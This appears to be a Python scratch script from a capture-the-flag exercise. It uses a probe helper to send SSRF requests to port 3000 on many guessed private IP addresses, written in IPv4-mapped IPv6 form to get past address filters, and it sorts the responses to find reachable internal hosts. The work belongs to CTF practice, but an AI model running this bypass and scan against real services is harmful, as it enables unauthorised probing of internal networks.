import sys,time,json,concurrent.futures
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe
ips=set()
def add(a,b,c):
    for h in [1,2,3,4]:
        ips.add(f"{a}.{b}.{c}.{h}")
# challenge-id based /24 guesses
for b in [17,18,19,20,16]:
    for c in [72,71,73,70,74,0,1]:
        add("172",b,c)
# 172.x.0.x for .5-.10 (in case app is at higher host)
# 10.x / 192.168.x common
for base in ["10.0.0","10.0.1","10.0.72","10.1.0","10.10.0","10.10.10","10.42.0","10.43.0","10.244.0","10.96.0","10.72.0","10.100.0","10.200.0",
             "192.168.0","192.168.1","192.168.50","192.168.72","192.168.100","192.168.122","192.168.99","192.168.56","192.168.65","10.88.0","10.89.0","10.89.1","10.0.2","10.0.3","10.0.4"]:
    add(*base.split("."))
ips=sorted(ips)
print("targets",len(ips),flush=True)
def one(ip):
    st,b=probe(f"http://[::ffff:{ip}]:3000/")
    try:
        j=json.loads(b); err=j.get("error",""); inner=j.get("status"); body=(j.get("body") or "")[:80]
    except Exception:
        err=b[:100]; inner=None; body=""
    if "Connection refused" in err or "NewConnectionError" in err:
        kind="REFUSED"
    elif "Timeout" in err or "timed out" in err.lower():
        kind="TIMEOUT"
    elif "blocked" in err:
        kind="BLOCKED"
    else:
        kind="RESP"
    return ip,kind,st,inner,body,err[:100]
t0=time.time()
with concurrent.futures.ThreadPoolExecutor(max_workers=4) as ex:
    for ip,kind,st,inner,body,err in ex.map(one, ips):
        if kind not in ("TIMEOUT","BLOCKED"):
            print(f"HIT {ip} kind={kind} st={st} inner={inner} body={body!r} err={err!r}", flush=True)
print("DONE in %.0fs"%(time.time()-t0))
